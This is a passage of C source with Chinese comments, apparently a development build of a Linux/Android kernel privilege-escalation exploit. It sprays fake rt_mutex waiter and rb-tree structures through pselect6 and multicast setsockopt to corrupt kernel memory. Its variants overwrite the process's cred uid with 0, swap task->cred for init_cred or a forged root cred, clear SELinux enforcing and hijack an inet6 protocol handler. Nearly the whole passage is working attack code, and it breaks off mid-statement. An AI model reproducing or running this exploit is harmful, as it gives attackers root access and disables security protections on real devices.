         * G12_PS_WADDR_MYCRED=1 ⇒ 目标 = g_my_cred + 4（cred->uid）。 */
        /* ★A562: 写目标 = g_task + off（例如 0x7f8 = task->cred 指针字段） */
        if (getenv("G12_PS_WADDR_TASKREL") && g_task) {
            *(uint64_t *)(fw + (_tri ? 0x20 : (_sw ? 0x40 : 0x48))) =
                (uint64_t)g_task + (uint64_t)strtoull(getenv("G12_PS_WADDR_TASKREL"), NULL, 0);
        } else if (getenv("G12_PS_WADDR_SLOT") &&
                   (getenv("G12_PS_WADDR_ABS") || (getenv("G12_PS_WADDR_MYCRED") && g_my_cred))) {
            /* ★A572: WADDR 写到指定代码槽（可逗号分隔多个），并把 0x18/0x20 之类按需覆盖 */
            const char *_sl = getenv("G12_PS_WADDR_SLOT"); char _buf[128]; int _k = 0;
            strncpy(_buf, _sl, sizeof _buf - 1); _buf[sizeof _buf - 1] = 0;
            { char *_t = _buf, *_comma;
              while (_t && *_t) {
                  _comma = strchr(_t, ',');
                  if (_comma) *_comma = 0;
                  *(uint64_t *)(fw + (uint64_t)strtoull(_t, NULL, 0)) =
                      getenv("G12_PS_WADDR_ABS") ? (uint64_t)strtoull(getenv("G12_PS_WADDR_ABS"), NULL, 0)
                                                 : (uint64_t)g_my_cred + 4ULL;
                  _k++;
                  if (_comma) _t = _comma + 1; else break;
              } }
            { char _b2[96]; snprintf(_b2, sizeof _b2, "waddr-slot=%s n=%d", _sl, _k); mark(_b2); }
        } else if (getenv("G12_PS_WADDR_ABS")) {
            *(uint64_t *)(fw + (_tri ? 0x20 : (_sw ? 0x40 : 0x48))) = (uint64_t)strtoull(getenv("G12_PS_WADDR_ABS"), NULL, 0);
        } else if (getenv("G12_PS_WADDR_MYCRED") && g_my_cred) {
            *(uint64_t *)(fw + (_tri ? 0x20 : (_sw ? 0x40 : 0x48))) = (uint64_t)g_my_cred + 4ULL;
            { }
        } else if (!getenv("G12_PS_NO_PRIO"))
            *(uint32_t *)(fw + (_tri ? 0x20 : (_sw ? 0x40 : 0x48))) = (uint32_t)(getenv("G12_PS_PRIO") ? atoi(getenv("G12_PS_PRIO")) : 120);
        /* ★A511: 必须等于 task->prio（普通进程 120），否则 +0x174 的 b.ne 会绕过 +0x198 的 w28 清零 ⇒ 必 BUG */
        *(uint64_t *)(fw + 0x50) = getenv("G12_PS_DL")
            ? (uint64_t)strtoull(getenv("G12_PS_DL"), NULL, 0)
            : 0x1234567800000000ULL;   /* ★A508: 低32位=wait_lock.val=0(trylock 成功)，
                                        *   高32位!=0 使 deadline 与 task->dl.deadline 不等 ⇒ w28=0 */
        *(uint64_t *)(fw + 0x58) = 0;                  /* mirror.wait_lock */
        /* ★A501: 第三块（fs+0x50..0x78）= exp 位图，do_select 会消费其中每个置位 bit.
         * 指针值会点亮大量 bit ⇒ 在 select 内部出事。故第三块必须全 0。 */
        *(uint64_t *)(fw + 0x58) = 0;
        *(uint64_t *)(fw + 0x60) = 0;
        *(uint64_t *)(fw + 0x68) = getenv("G12_PS_LM_SENTINEL")
            ? (uint64_t)strtoull(getenv("G12_PS_LM_SENTINEL"), NULL, 0)
            : waiter;   /* ★A508: leftmost=waiter（requeue 需要 waiter==top_waiter） */
        *(uint64_t *)(fw + 0x70) = getenv("G12_PS_OWNER_INIT")     /* ★A515: owner=init_task（>1 且 pi_blocked_on=0） */
            ? (uint64_t)(g_text + OFF_INIT_TASK)
            : getenv("G12_PS_OWNER_ABS")     /* ★A497: 哨兵实验 */
            ? (uint64_t)strtoull(getenv("G12_PS_OWNER_ABS"), NULL, 0)
            : (getenv("G12_PS_OWNER_REL")
               ? (uint64_t)(g_text + (uint64_t)strtoull(getenv("G12_PS_OWNER_REL"), NULL, 0))
               : 0);   /* ★A494: owner=0 ⇒ 走 +0x2f8 的 cbz 分支，绕开 +0x2fc..+0x30c 的 *(owner+0x38)!=lock 断言 */
        if (0) (void)(g_text + OFF_INIT_TASK);   /* ★A492: owner 固定 = init_task
                                                              *  必须 >1 且 != top_task(被 boost 的 task)，否则 -EDEADLK 早退 */
        { struct rlimit rl; rl.rlim_cur = rl.rlim_max = (rlim_t)(nfds + 1024); setrlimit(RLIMIT_NOFILE, &rl); }
        { int k, _ok = 0; for (k = 0; k < (int)nfds; k++) { if (open("/dev/null", O_RDONLY) < 0) break; _ok++; }
          /* ★A543: 诊断 —— 实际打开了多少 fd。写回结果 = 输入 ∩ 就绪；只有 fd 全开才原样保留我们的值 */
          if (getenv("G12_PS_FDS_MARK")) { char _m[96];
            snprintf(_m, sizeof _m, "ps-fds=%d/%ld errno=%d", _ok, (long)nfds, errno); mark(_m); } }
        { long rep = getenv("G12_SPRAY_LOOP") ? strtol(getenv("G12_SPRAY_LOOP"), NULL, 0) : 3; long k2;
          for (k2 = 0; k2 < rep; k2++) {
              struct timeval tv0; tv0.tv_sec = 0; tv0.tv_usec = 0;
              long r = syscall(SYS_pselect6, (int)nfds, fsp, fsp + szf, fsp + 2 * szf, &tv0, (void *)0);
              g_stamp_ret = (r < 0) ? -errno : (int)r; g_stamp_errno = errno;
          } }
        g_ps_ret = g_stamp_ret;
        g_w_stamped = 1; __sync_synchronize();
        /* ★A563: 忙等 park 会多线程烧 CPU 触发 watchdog；改成 futex 阻塞睡眠（此 syscall 在 cred 交换之前） */
        if (getenv("G12_PARK_FUTEX")) {
            static volatile int _pw;
            for (;;) syscall(SYS_futex, (int *)&_pw, 0 /*FUTEX_WAIT*/, 0, NULL, NULL, 0);
        }
        /* 喷涂后绝不能有 syscall（mark/printf 都会覆盖）：由 main 侧读 g_stamp_ret 输出 */
        for (;;) __asm__ __volatile__("yield" ::: "memory");
    }
    if (getenv("G12_CLEAN1")) {  /* \u2605A235: \u8bbe\u8ba1\u597d\u7684\u5e72\u51c0\u9000\u51fa\u914d\u65b9 \u2014\u2014 \u8ba9\u94fe\u5728 [12] \u7ed3\u675f\uff08\u4e0d wake\u3001\u4e0d\u52a8 pi_tree\uff09
                                  * lock@buf+0x00(wait_lock/rb_root/leftmost/owner)
                                  * X(fake waiter)@buf+0x30 : prio=50 < waiter 110 \u21d2 \u63d2\u5230 X \u53f3\u4fa7\uff0cleftmost \u4fdd\u6301 X
                                  * waiter@buf+0x80 : pc/right/left/task/lock/prio */
        /* ★A462: ip_mc_msfilter 需要明确的接口索引（gf_interface=0 ⇒ -EADDRNOTAVAIL=99，MCAST 喷涂一直失败） */
        { unsigned _ifi = 0;
          const char *_ifn = getenv("G12_MC_IF");
          if (_ifn && _ifn[0]) _ifi = if_nametoindex(_ifn);
          if (!_ifi) _ifi = pick_ifindex();
          if (!_ifi) _ifi = 0;   /* ★A465: 0 ⇒ 让内核按组地址自选设备（不要再用 lo=1） */
          *(uint32_t *)(buf + 0x00) = _ifi;
          g_ifidx = _ifi;
          { char _b[96]; snprintf(_b, sizeof _b, "ifidx=%u wlan0=%u eth0=%u", _ifi,
              (unsigned)if_nametoindex("wlan0"), (unsigned)if_nametoindex("eth0")); mark(_b);
            { char _c[96]; snprintf(_c, sizeof _c, "ifpick=%u gi=%u mr_idx=%u",
                pick_ifindex(), _ifi, (unsigned)(int)*(uint32_t *)(buf + 0x00)); mark(_c); } }
        }
        uint64_t _bufa = g_stack_base + 0x3c60UL;
        uint64_t _Xa   = _bufa + 0x30UL;
        uint64_t _lk   = _bufa + 0xD8UL;   /* ★A437: mirror 放在 waiter(0x80..0xD0) 之后，避开 family@0x08 与 waiter 字段 */
        uint64_t _pc4;
        if (getenv("G12_MC_TASKREL"))   /* ★A455: 用 task 字段做靶（comm 等），先验证链路能否干净跑完 */
            _pc4 = ((uint64_t)g_task + (uint64_t)strtoull(getenv("G12_MC_TASKREL"), NULL, 0)) - 8ULL;
        else
            _pc4 = ((uint64_t)g_my_cred + 4ULL - 8ULL);
        _pc4 |= (getenv("G12_MC_BLACK") ? 1ULL : 0ULL);
        /* ---- mirror @ buf+0xB0：真实偏移（A437，QEMU ptype 实测）
         *   wait_lock@+0x00  rb_root.rb_node@+0x08  rb_leftmost@+0x10  owner@+0x18 */
        *(uint64_t *)(buf + 0xD8) = 0;          /* wait_lock */
        *(uint64_t *)(buf + 0xE0) = _Xa;        /* waiters.rb_root.rb_node = X */
        *(uint64_t *)(buf + 0xE8) = _Xa;        /* waiters.rb_leftmost    = X */
        *(uint64_t *)(buf + 0xF0) = (uint64_t)g_task;   /* ★A443: owner 必须 >1（QEMU 反汇编 +156: owner<=1 ⇒ 直接退出） */
        /* ---- 假节点 X @ buf+0x30 ---- */
        *(uint64_t *)(buf + 0x30) = 0;          /* X.tree.pc */
        *(uint64_t *)(buf + 0x38) = 0;          /* X.rb_right */
        *(uint64_t *)(buf + 0x40) = 0;          /* X.rb_left */
        *(uint64_t *)(buf + 0x60) = (uint64_t)g_task;   /* X.task */
        *(uint64_t *)(buf + 0x68) = _lk;        /* X.lock = mirror */
        *(uint32_t *)(buf + 0x70) = 200;        /* X.prio > waiter(110) ⇒ less=true ⇒ requeue=1 */
        *(uint64_t *)(buf + 0x78) = 0;          /* X.deadline */
        /* ---- waiter @ buf+0x80 ---- */
        *(uint64_t *)(buf + 0x80) = _pc4;       /* tree.pc = (cred+4-8)|RED */
        *(uint64_t *)(buf + 0x88) = 0;          /* rb_right = 0 ⇒ 写 0（同时是 gf_fmode=0） */
        *(uint64_t *)(buf + 0x90) = 0;          /* rb_left  = 0 */
        *(uint64_t *)(buf + 0x98) = 0;          /* pi_tree.pc */
        *(uint64_t *)(buf + 0xA0) = 0;
        *(uint64_t *)(buf + 0xA8) = 0;
        *(uint64_t *)(buf + 0x80 + 0x30) = (uint64_t)g_task;   /* waiter.task */
        *(uint64_t *)(buf + 0x80 + 0x38) = _lk;                /* waiter.lock = mirror */
        *(uint32_t *)(buf + 0x80 + 0x40) = 110;                /* waiter.prio */
        *(uint64_t *)(buf + 0x80 + 0x48) = 0;                  /* waiter.deadline */
        *(uint64_t *)(buf + 0xc8) = 0;          /* deadline */
        if (getenv("G12_HIJACK")) {
            /* ★A574: 函数表劫持布局（buf = waiter-0x80，waiter@buf+0x80）
             *   假锁 @ buf+0x28（sin_zero 填充区）：wait_lock=0、rb_node(lk+0x10)=0、
             *      rb_leftmost(lk+0x18)=0、owner(lk+0x20)=0
             *   waiter.pc      = 要写的值 = 假 inet6_protocol 地址（buf+0xC8）
             *   waiter.rb_right= 0（走 +0x78 的 str pc,[rb_left] 分支）
             *   waiter.rb_left = 写目标 = &inet6_protos[17]
             *   假 inet6_protocol @ buf+0xC8 { handler=毒、err_handler=0、flags=0xA }
             */
            uint64_t _lk2 = _bufa + 0x28UL;
            uint64_t _proto = _bufa + 0xC8UL;
            uint64_t _tgt = getenv("G12_SAFE_DEFAULT")
                ? (_bufa + 0xE0UL)                                   /* ★A674: 安全默认靶（页内） */
                : (0xffffff800ac2df48ULL + 17ULL * 8ULL);             /* &inet6_protos[17]（不可写段！） */
            *(uint64_t *)(buf + 0x28) = 0;      /* wait_lock（低32位=0 ⇒ trylock 成功） */
            /* ★A608: requeue 的 rb_link_node 会把 parent 当非空用（KP2040 fault=0x8 = [0+8]）。
             * 给 waiters.rb_node 放一个页内合法假节点（buf+0x50，位于锁与 waiter 之间的空白区）：
             *   pc=0（黑根）、right=0、left=0 ⇒ 插入时 parent 非空、link 指向我们自己的页。 */
            *(uint64_t *)(buf + 0x38) = getenv("G12_TREE_ROOT")
                ? (_bufa + 0x50UL) : 0;         /* lk+0x10 waiters.rb_node */
            if (getenv("G12_TREE_ROOT")) {
                /* ★A608b: 红黑再平衡在 rb_insert_color_cached+0x44 会做 ldr x10,[parent_pc,#8]；
                 * 若 parent_pc 为 0 就 fault 0x8（KP2040/2045）。让假根**自指**（黑、parent=自己）
                 * ⇒ [self+8] 落在我们自己的盖章页内，永远可读。 */
                *(uint64_t *)(buf + 0x50) = (_bufa + 0x50UL);
                *(uint64_t *)(buf + 0x58) = 0;  /* fake_root.rb_right */
                *(uint64_t *)(buf + 0x60) = 0;  /* fake_root.rb_left  */
            }
            /* ★A592: leftmost 设成 waiter 自身 —— 反汇编 +0x7e4 的退出路径要求
             * leftmost->lock == lock（waiter+0x38 已是 lk ✓）且 leftmost->task 可唤醒
             * （waiter+0x30 = g_task ✓）⇒ 走 +0x820 wake_up_process → +0x828 unlock_irq → 干净返回。 */
            /* ★A612: leftmost 若指向 waiter 自身，requeue 后 waiter==top_waiter(lock) 成立，
             * 就会走 rt_mutex_dequeue_pi/enqueue_pi（chain+0x5dc 的插入）→ fault 0x8。
             * 改为指向页内另一个假节点（buf+0x50）：prerequeue_top == top == 假节点，
             * 两个 pi 分支都不成立 ⇒ 跳过 pi 插入，同时 erase 仍走 +0x78 完成写入。 */
            *(uint64_t *)(buf + 0x40) = getenv("G12_LM_FAKE")
                ? (_bufa + 0x50UL)
                : (getenv("G12_LM_WAITER") ? (g_stack_base + g_waiter_off) : 0);
            *(uint64_t *)(buf + 0x48) = getenv("G12_OWNER_TASK")
                ? (uint64_t)g_task : 0;        /* lk+0x20 owner（★A587: 可设成合法 task 让唤醒路径通过） */
            *(uint64_t *)(buf + 0x80) = _proto; /* waiter.pc = 写入值 */
            *(uint64_t *)(buf + 0x88) = getenv("G12_SENTINEL")
                ? (uint64_t)strtoull(getenv("G12_SENTINEL"), NULL, 0)   /* ★A582: 唯一哨兵，自证落地 */
                : 0;      /* waiter.rb_right = 0（内核只读用户缓冲，不回写 family） */
            *(uint64_t *)(buf + 0x90) = _tgt;   /* waiter.rb_left = 写目标 */
            if (getenv("G12_CREDHACK")) {   /* ★A610: 按公开实现的做法：把 init_cred 直接写进 task->cred
                                              * （不再伪造 cred）。副作用会写 [init_cred+8]（他们的实现里是
                                              * init_cred.gid/suid，事后用 leaf-zero 修）；我们这里先验证
                                              * 该页是否可写、以及写完能否走到用户态。 */
                *(uint64_t *)(buf + 0x80) = (uint64_t)strtoull(getenv("G12_CREDHACK"), NULL, 0);
                *(uint64_t *)(buf + 0x90) = (uint64_t)g_task + (getenv("G12_CRED_REAL") ? 0x7f0ULL : 0x7f8ULL);
                { char _cb8[144]; snprintf(_cb8, sizeof _cb8, "credhack val=%s tgt=%llx slot=%s",
                    getenv("G12_CREDHACK"), (unsigned long long)((uint64_t)g_task + (getenv("G12_CRED_REAL") ? 0x7f0ULL : 0x7f8ULL)),
                    getenv("G12_CRED_REAL") ? "real_cred" : "cred"); mark(_cb8); }
            } else if (getenv("G12_PIW_EMPTY")) {   /* ★A609: leaf-zero 写 0 到 task->pi_waiters.rb_node(0x8E0)
                                              * ⇒ chain+0x5dc 的 insert 走空树分支（会显式清零 node->pc，
                                              *   不触发 rb_insert_color_cached+0x44 的 [0+8] 崩溃）。 */
                *(uint64_t *)(buf + 0x80) = 0;
                *(uint64_t *)(buf + 0x90) = (uint64_t)g_task + 0x8e0ULL;
                { char _cb7[128]; snprintf(_cb7, sizeof _cb7, "piw-empty tgt=%llx pc=0",
                    (unsigned long long)((uint64_t)g_task + 0x8e0ULL)); mark(_cb7); }
            } else if (getenv("G12_NULL_PBO")) {   /* ★A606: leaf-zero 写 0 到 task->pi_blocked_on(0x8F8)
                                             * pc=0 ⇒ rb_erase_cached 走 +0x128 干净返回；
                                             * 写进去的 0 正好清掉悬垂指针 ⇒ chain 在 +0x608 看到 NULL、
                                             * next_lock=0 ⇒ 从 +0x648 干净退出。 */
                *(uint64_t *)(buf + 0x80) = 0;
                *(uint64_t *)(buf + 0x90) = (uint64_t)g_task + 0x8f8ULL;
                { char _cb6[128]; snprintf(_cb6, sizeof _cb6, "nullpbo tgt=%llx pc=0",
                    (unsigned long long)((uint64_t)g_task + 0x8f8ULL)); mark(_cb6); }
            } else if (getenv("G12_LEAFZERO_SCRATCH")) {   /* ★A590b: leaf-zero 但目标 = 自家喷涂页（无害诊断） */
                *(uint64_t *)(buf + 0x80) = 0;
                *(uint64_t *)(buf + 0x90) = _bufa + 0xE0UL;
                { char _cb4[128]; snprintf(_cb4, sizeof _cb4, "leafzero-scratch tgt=%llx",
                    (unsigned long long)(_bufa + 0xE0UL)); mark(_cb4); }
            } else if (getenv("G12_LEAFZERO2_PROBE")) {
                /* ★A678 决定性探针：leaf 分支(rb_left==0 ⇒ +0x168)到底走不走？
                 * 令 pc = 0xdead0000（未映射）、rb_left = rb_right = 0：
                 *   +0x16c x8 = pc&~3 = 0xdead0000
                 *   +0x174 ldr x11,[x8,#16]  ⇒ **读 0xdead0010**（WnR=0）
                 * ⇒ 唯一签名：pc=rb_erase_cached+0x174, fault=00000000dead0010, WnR=0
                 * 若只看到 +0x80/+0x88（WnR=1）⇒ 说明 rb_left 未被写成 0 ⇒ 印章没覆盖 buf+0x90。*/
                /* ★A681: 允许给 MCAST(buf) 通道一个可配毒值，用于与 _hb 通道做双毒值判别 */
                *(uint64_t *)(buf + 0x80) = getenv("G12_BUF_PC")
                    ? (uint64_t)strtoull(getenv("G12_BUF_PC"), NULL, 0) : 0xdead0000ULL;
                *(uint64_t *)(buf + 0x88) = 0;               /* rb_right = 0 */
                *(uint64_t *)(buf + 0x90) = 0;               /* rb_left  = 0 → leaf 分支 */
                if (getenv("G12_FILLPROBE")) {   /* ★A681: buf 通道逐槽唯一毒值（0xdead1000+8k）*/
                    int _k; for (_k = 0; _k < 17; _k++) {
                        if (_k == 1) continue;   /* ★A682: buf+0x88 是 MCAST 的 family/gf_fmode 字段，
                                                  *   毒化它会让 setsockopt 校验失败 ⇒ 整条盖章不发生（实测 fault 全 0）*/
                        *(uint64_t *)(buf + 0x80 + 8 * _k) = 0xdead1000ULL + (uint64_t)(8 * _k);
                    }
                    mark("fillprobe-buf 0xdead1000+8k @buf+0x80");
                }
                mark("leafprobe pc=0xdead0000 rbL=rbR=0");
            } else if (getenv("G12_RAMPPROBE")) {
                /* ★A690 斜坡标定：buf+0x80+8k = 0xdead0000+8k（k=1 即 0x88 必须留 0，
                 * 那是 MCAST 的 gf_fmode）。这样**常见的 +0x20 崩溃**里的 x8(node->rb_left)
                 * 与 x9(node->rb_right) 就直接读出"哪个槽落到了哪儿"，不必等 0.57% 的干净落地。*/
                { int _k; for (_k = 0; _k < 17; _k++) {
                      if (_k == 1) continue;
                      *(uint64_t *)(buf + 0x80 + 8 * _k) = 0xdead0000ULL + (uint64_t)(8 * _k);
                  } }
                mark("rampprobe ramp@buf80 skip88");
            } else if (getenv("G12_CREDTEST2") && g_my_cred) {
                /* ★A694 形态(c)：rb_left==0 且 rb_right!=0 ⇒
                 *   +0x180 *(pc&~3+8) = rb_right    （第一笔，落自家栈页，无害）
                 *   +0x188 *(rb_right)  = pc        （第二笔，落 cred->uid）
                 *   +0x18c ret                      （**干净返回，不 panic**）
                 * 令 pc = _bufa+0xD8（于是 pc&~3+8 = _bufa+0xE0 自家可写页），
                 * rb_right = cred+4 ⇒ getuid() 会变成 (uint32)(_bufa+0xD8) —— 可识别！
                 * 若看门狗读到这个值，就证明泄漏到的 cred 确实是**我们进程的**。*/
                uint64_t _x = (uint64_t)_bufa + 0xD8ULL;
                *(uint64_t *)(buf + 0x80) = _x;
                *(uint64_t *)(buf + 0x88) = (uint64_t)g_my_cred + 4ULL;
                *(uint64_t *)(buf + 0x90) = 0;
                { char _c2[144]; snprintf(_c2, sizeof _c2, "credtest2 pc=%llx tgt=%llx",
                    (unsigned long long)_x, (unsigned long long)((uint64_t)g_my_cred + 4ULL)); mark(_c2); }
            } else if (getenv("G12_CREDTEST") && g_my_cred) {
                /* ★A693 判定"泄漏到的 cred 到底是不是我们的"：
                 * 形态(a)：*(rb_left) = pc。令 rb_left = cred+4、pc = 0xdead0000（有毒但可识别）
                 * ⇒ 若这个 cred 属于本进程，getuid() 会变成 0xdead0000=3735928576（而不是 2000）。
                 * 写入后会在 +0x88 解引用 pc 而 panic，但**写已发生**，看门狗能先读到 uid。*/
                *(uint64_t *)(buf + 0x80) = 0xdead0000ULL;
                *(uint64_t *)(buf + 0x88) = 0;
                *(uint64_t *)(buf + 0x90) = (uint64_t)g_my_cred + 4ULL;
                { char _ct[128]; snprintf(_ct, sizeof _ct, "credtest tgt=%llx val=dead0000",
                    (unsigned long long)((uint64_t)g_my_cred + 4ULL)); mark(_ct); }
            } else if (getenv("G12_LZ_SEL_KASLR") && g_slide_ok) {
                /* ★A701: 靶 = selinux_state = g_text + 0x44AF000 + slide
                 *   （本机 selinux_init 反汇编：memset(0xffffff800c52f000,0,0x20) ⇒ selinux_state，
                 *     0xc52f000-0x8080000 = 0x44AF000；enforcing 在 +1）
                 * pc = selinux_state-8 ⇒ leaf 分支写 *(selinux_state+0)=0 ⇒ enforcing=0 */
                uint64_t _ss = g_text + g_slide + 0x44AF000ULL;
                *(uint64_t *)(buf + 0x80) = _ss - 8ULL;
                *(uint64_t *)(buf + 0x88) = 0;
                *(uint64_t *)(buf + 0x90) = 0;
                { char _ls[160]; snprintf(_ls, sizeof _ls, "lz-sel-kaslr pc=%llx tgt=%llx",
                    (unsigned long long)(_ss - 8ULL), (unsigned long long)_ss); mark(_ls); }
            } else if (getenv("G12_LZ_SEL")) {
                /* ★A695: leaf-zero 固定靶 = selinux_state（本机反汇编自 selinux_init：
                 *   adrp x19,0xffffff800c52f000 ; memset(x19,0,0x20) ⇒ selinux_state 基址
                 *   strb w8,[x19,#2] ⇒ checkreqprot@+2 ⇒ enforcing@+1
                 * 写 *(selinux_state+0)=0 ⇒ enforcing=0 ⇒ getenforce 变 Permissive（判据 B）,
                 * **不需要 cred 泄漏**。
                 * pc = selinux_state-8 ⇒ (pc&~3)+8 = selinux_state（leaf 分支 clean ret）。*/
                *(uint64_t *)(buf + 0x80) = 0xffffff800c52eff8ULL;
                *(uint64_t *)(buf + 0x88) = 0;
                *(uint64_t *)(buf + 0x90) = 0;
                mark("lz-sel pc=ffffff800c52eff8 tgt=ffffff800c52f000");
            } else if (getenv("G12_LEAFZERO2") && g_my_cred) {
                /* ★A677 参考实现(xiaobright/ghostlock-hlk-al00 EXPLOIT.md)的 write 变体表：
                 *   leaf-zero: [pc+8] = 0，**无副作用**
                 * 本机反汇编对应路径：rb_left==0 ⇒ +0x168 分支 ⇒ str x9,[x8,#8]，
                 *   其中 x9 = node->rb_right、x8 = node->pc & ~3。
                 * ⇒ 令 pc = cred-4、rb_left = rb_right = 0，则 *(cred+4) = 0（uid=0），
                 *   且**不会**把 root->rb_node 写成目标 ⇒ 链不会在 enqueue 崩。*/
                *(uint64_t *)(buf + 0x80) = (uint64_t)g_my_cred - 4ULL;  /* node->pc = cred-4 */
                *(uint64_t *)(buf + 0x88) = 0;                            /* rb_right = 0 */
                *(uint64_t *)(buf + 0x90) = 0;                            /* rb_left  = 0（走 +0x168 分支）*/
                { char _cbL[144]; snprintf(_cbL, sizeof _cbL, "leafzero2 cred=%llx tgt=%llx (leaf,no-side)",
                    (unsigned long long)g_my_cred, (unsigned long long)((uint64_t)g_my_cred + 4ULL)); mark(_cbL); }
            } else if (getenv("G12_LEAFZERO") && g_my_cred) {   /* ★A590: pc=0 + rb_left=cred+4 ⇒ 干净写 0 到 cred->uid */
                *(uint64_t *)(buf + 0x80) = 0;                        /* waiter.pc = 0（leaf-zero） */
                *(uint64_t *)(buf + 0x90) = (uint64_t)g_my_cred + 4ULL; /* rb_left = cred->uid */
                { char _cb3[128]; snprintf(_cb3, sizeof _cb3, "leafzero cred=%llx tgt=%llx",
                    (unsigned long long)g_my_cred, (unsigned long long)((uint64_t)g_my_cred + 4ULL)); mark(_cb3); }
            } else if (getenv("G12_HIJ_TGT_ABS")) {    /* ★A589: 任意目标/任意值（用于判页面可写性） */
                *(uint64_t *)(buf + 0x80) = (uint64_t)strtoull(getenv("G12_HIJ_VAL_ABS"), NULL, 0);
                *(uint64_t *)(buf + 0x90) = (uint64_t)strtoull(getenv("G12_HIJ_TGT_ABS"), NULL, 0);
                { char _cb2[128]; snprintf(_cb2, sizeof _cb2, "hij tgt=%s val=%s",
                    getenv("G12_HIJ_TGT_ABS"), getenv("G12_HIJ_VAL_ABS")); mark(_cb2); }
            } else if (getenv("G12_CREDHIJACK")) {     /* ★A577: 目标换成 task->cred，写入值换成假 cred 地址 */
                uint64_t _fake = _bufa + 0xE0UL;
                *(uint64_t *)(buf + 0x80) = _fake;                 /* 写入值 = 假 cred 地址 */
                /* ★A599: /proc/<pid>/status 的 Uid 走 get_task_cred() ⇒ [task,#2032]=real_cred(0x7f0)；
                 * 进程内 getuid 走 [task,#2040]=cred(0x7f8)。两者不同，必须分开试。 */
                *(uint64_t *)(buf + 0x90) = (uint64_t)g_task
                    + (getenv("G12_CRED_REAL") ? 0x7f0ULL : 0x7f8ULL);
                { char _cb[128]; snprintf(_cb, sizeof _cb, "credhijack val=%llx tgt=%llx fake=%llx slot=%s",
                    (unsigned long long)_fake, (unsigned long long)((uint64_t)g_task
                        + (getenv("G12_CRED_REAL") ? 0x7f0ULL : 0x7f8ULL)),
                    (unsigned long long)_fake, getenv("G12_CRED_REAL") ? "real_cred" : "cred"); mark(_cb); }
            }
            *(uint64_t *)(buf + 0x98) = 0;      /* pi_tree.pc */
            *(uint64_t *)(buf + 0xA0) = 0;
            *(uint64_t *)(buf + 0xA8) = 0;
            *(uint64_t *)(buf + 0x80 + 0x30) = getenv("G12_WTASK_ZERO")
                ? 0 : (uint64_t)g_task;                       /* ★A588: waiter.task（0 = 不锁外部 task 的 pi_lock） */
            *(uint64_t *)(buf + 0x80 + 0x38) = _lk2;              /* waiter.lock = 假锁 */
            *(uint32_t *)(buf + 0x80 + 0x40) = getenv("G12_WPRIO")
                ? (uint32_t)atoi(getenv("G12_WPRIO")) : 110;      /* ★A591: waiter.prio（与 task->prio 相等可跳过 requeue） */
            *(uint64_t *)(buf + 0x80 + 0x48) = 0;
            *(uint64_t *)(buf + 0xC8) = 0xdead0000dead0000ULL;    /* handler = 毒 PC */
            *(uint64_t *)(buf + 0xD0) = 0;                        /* err_handler */
            *(uint32_t *)(buf + 0xD8) = 0x0A;                     /* NOPOLICY|FINAL */
            { char _hb[160]; snprintf(_hb, sizeof _hb,
                "hijack lk=%llx proto=%llx tgt=%llx", (unsigned long long)_lk2,
                (unsigned long long)_proto, (unsigned long long)_tgt); mark(_hb); }
            /* ★A577: 在盖章区尾部布置假 cred（uid/euid/gid 全 0，usage=1） */
            { int _z; for (_z = 0; _z < 0x60; _z++) *(unsigned char *)(buf + 0xE0 + _z) = 0;
              *(uint32_t *)(buf + 0xE0) = 1;        /* cred->usage */
              *(uint32_t *)(buf + 0xE0 + 4) = 0;    /* uid */
              *(uint32_t *)(buf + 0xE0 + 0x14) = 0; /* euid */
              *(uint32_t *)(buf + 0xE0 + 0x18) = 0; /* gid */
              mark("fakecred-staged"); }
            /* ★A616b: **低位假 cred**（buf+0x00）。必须放在 A577 清零之后，
             * 且 fake tss 不能落在 0xE0..0x13F（那是 A577 清零区）⇒ 放 buf+0xF0。
             *   · 写入值 = 可写页地址（buf 起点）⇒ rb_erase 的 +0x88/+0x94 副作用都在我们页内；
             *   · cred->security 指向页内 tss{sid=1} ⇒ SELinux 不会因 NULL 打死 mark()。*/
            if (getenv("G12_PC_WAITER")) {   /* ★A627: 对照组 —— pc 设成 waiter 自身地址。
                                              * chain 的 +0x31c 判断 pc==node ⇒ 跳过 erase ⇒ 完全不写。
                                              * 用途：同样的落地概率但不产生写入，用于排除"落地但没写"。 */
                *(uint64_t *)(buf + 0x80) = (uint64_t)(g_stack_base + g_waiter_off);
                { char _cbA[128]; snprintf(_cbA, sizeof _cbA, "pc-waiter waiter=%llx (no erase)",
                    (unsigned long long)(g_stack_base + g_waiter_off)); mark(_cbA); }
            } else if (getenv("G12_LAND_PROBE")) {
                /* ★A629 落地探测器：把 erase 的写目标设成**未映射魔数** 0xdead0000。
                 * 依 KP2008 实测签名：erase 一旦执行 ⇒ fault=00000000dead0000、pc=rb_erase_cached+0x80。
                 * 不执行 ⇒ 干净返回、无 KP。⇒ 每一次开机都能**确定性地**判定"是否落地"。*/
                *(uint64_t *)(buf + 0x80) = 0x1a2b3c4d5e6f7788ULL;   /* 写入值（≠waiter ⇒ 不跳过 erase） */
                *(uint64_t *)(buf + 0x88) = 0;                        /* rb_right=0 ⇒ 走 +0x80 那条写路径 */
                *(uint64_t *)(buf + 0x90) = 0xdead0000ULL;            /* ★未映射目标 */
                /* ★A632: 关键结构判断（本机反汇编 rb_erase_cached）
                 *   +0x0c ldr x11,[root+8] ; +0x10 cmp x11,node ; +0x14 b.eq +0x64
                 *   ⇒ 当 node == root->rb_leftmost 时走 +0x64 的 **leftmost 修补分支**，
                 *     那条分支**不做 +0x80 的写**，而是拿 node->pc 当 parent 指针去解引用
                 *     （= KP2083 的 fault=魔数&~3+8, pc=+0x144）。
                 *   所以 LM_WAITER（leftmost=waiter）**天然把写路径堵死**。
                 * ⇒ 要让 erase 走 +0x78 的写分支，必须：
                 *   (a) node->rb_right(buf+0x88)=0      ← 我们已置 0
                 *   (b) root->rb_leftmost != node        ← 用页内假节点顶替
                 *   (c) leftmost->lock(假节点+0x38) == lock(=buf+0x28)
                 * 冲突：旧 G12_LM_FAKE 的假节点在 buf+0x50 ⇒ +0x38 = buf+0x88 = rb_right，
                 *       两者不可兼得。故改用 buf+0xA0 作假 leftmost（其 +0x38 = buf+0xD8）。*/
                if (getenv("G12_LM_FAKE2")) {
                    *(uint64_t *)(buf + 0x40) = _bufa + 0xA0UL;   /* leftmost = 页内假节点 */
                    *(uint64_t *)(buf + 0xA0) = _bufa + 0xA0UL;   /* 假节点 pc 自指（黑、parent=self） */
                    *(uint64_t *)(buf + 0xD8) = _lk2;             /* ★ 假节点+0x38 == lock */
                    { char _cbB[128]; snprintf(_cbB, sizeof _cbB, "lm-fake2 leftmost=%llx lock=%llx",
